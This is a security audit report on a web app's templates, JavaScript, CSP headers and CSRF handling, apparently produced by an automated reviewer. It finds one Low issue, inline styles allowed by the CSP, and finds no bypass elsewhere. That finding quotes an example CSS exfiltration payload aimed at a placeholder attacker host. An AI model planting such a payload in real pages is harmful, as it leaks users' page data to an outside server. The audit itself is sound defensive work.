# Web front-end security audit — 2026-11-28

Baseline: `f807fc4` (branch `feat/courses`). Auditor: swarm worker `web-frontend`.
Scope: Jinja2 templates under `app/templates/`, static JavaScript under `app/static/`,
`app/security_headers.py`, `app/access_log.py`, CSRF handling in `app/main.py`.

Note from the coordinator: this area came back clean apart from one Low finding. The
verifier re-checked the CSRF/CSP/XSS claims independently in `08-verification.md`.

## Findings

| ID | Severity | Title | File:Line | Evidence | Exploit | Suggested fix |
|----|----------|-------|-----------|----------|---------|---------------|
| WEB-01 | Low | CSP permits `unsafe-inline` in `style-src` | `app/security_headers.py:10` | `'Content-Security-Policy': "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'"` | Only exploitable after a style-injection primitive exists (a future template that reflects a value into a `style` attribute). Then CSS can exfiltrate attribute values via `background:url(https://attacker/?c=…)` and overlay content. Script execution is not possible: `script-src 'self'` holds and no inline `<script>` exists. | Move the few inline styles into `app/static/` stylesheets, then drop `'unsafe-inline'`. Track as hardening, not as a live flaw. |

## Observations (no ID, no demonstrable failure)

- **Template auto-escaping.** `Jinja2Templates` (`app/main.py:95`) defaults to
  `autoescape=True` for `.html`. No `|safe` filter and no `Markup` is used anywhere in
  `app/templates/` or the Python that feeds it (grep for `|safe`, `|tojson`, `Markup` over
  `app/` returns only SQLAlchemy `contains(..., autoescape=True)`).
- **No server data inside `<script>` blocks.** Every template loads external scripts only
  (`script-src 'self'` needs no nonce).
- **Attribute interpolation in generated HTML is escaped.** 28 `innerHTML` assignments
  exist in `app/static/`; every interpolation of server or user data goes through
  `escapeHtml()` (`app/static/common.js:11-15`), which escapes `<`, `>`, `&`, `"`, `'`.
  No inline event handlers are generated; row actions are wired by delegated listeners,
  consistent with a CSP without `unsafe-inline` for scripts.
- **CSRF double-submit is consistent.** `app/cookies.py:26-35` sets every cookie
  `HttpOnly`, `Secure` (when configured), `SameSite=Lax`, `Path=/`, `__Host-` prefixed.
  The CSRF value is therefore *not* read from the cookie by JavaScript: it is rendered
  into `<meta name="csrf-token">` (`dashboard.html:6`, `admin.html:6`,
  `course_join.html:6`) and into hidden form fields, and compared server-side against the
  cookie with `secure_equals` (constant time, `app/main.py:399-402`). Making the cookie
  readable by JS would be a regression, not a fix.
- **Form-token fallback fails closed.** `app/main.py:184-192` only accepts a POST without
  `X-CSRF-Token` for `/login/local` and `/admin/tokens/search`; both endpoints declare
  `csrf_token: str = Form(...)` (mandatory) and reject a mismatch with 403
  (`app/main.py:576-578`, `app/main.py:455-456`). `/admin/tokens/search` additionally
  requires `Depends(get_current_admin)`. No bypass found.
- **Error pages and caching.** `SecurityHeadersMiddleware` adds the header set to every
  HTTP response, so 404/500 get CSP, `X-Frame-Options: DENY` and
  `Cache-Control: no-store`; the 500 handler (`app/main.py:210-217`) also passes
  `headers_for_path(...)` explicitly. The `Referrer-Policy: no-referrer` special case for
  `/oauth/openid/callback` (`app/security_headers.py:9`) is correct and that response is
  `no-store` as well, so the authorization code cannot be cached.
- **Access log cannot be injected.** `app/access_log.py:43-49` logs the matched route
  template (`scope["route"].path`) or the literal `"/static"`/`"unmatched"` — never the raw
  path, query string or headers — through a parameterised `%s` logger call, so control
  characters from a crafted URL never reach the log. Query strings (OAuth codes) are
  deliberately never logged.
- **Password fields.** `app/templates/login_local.html` sets no `autocomplete` attribute;
  browser password saving is acceptable for this form, so this is not recorded as a
  finding.

## Limits of this review

Reviewed by reading source only; no browser was used to verify runtime behaviour of the
CSP (no live deployment, no headless browser in this environment). Statements about
browser enforcement (that `unsafe-inline` for styles offers no script execution, that
`__Host-` prevents sibling-subdomain planting) rely on the CSP and cookie specifications.
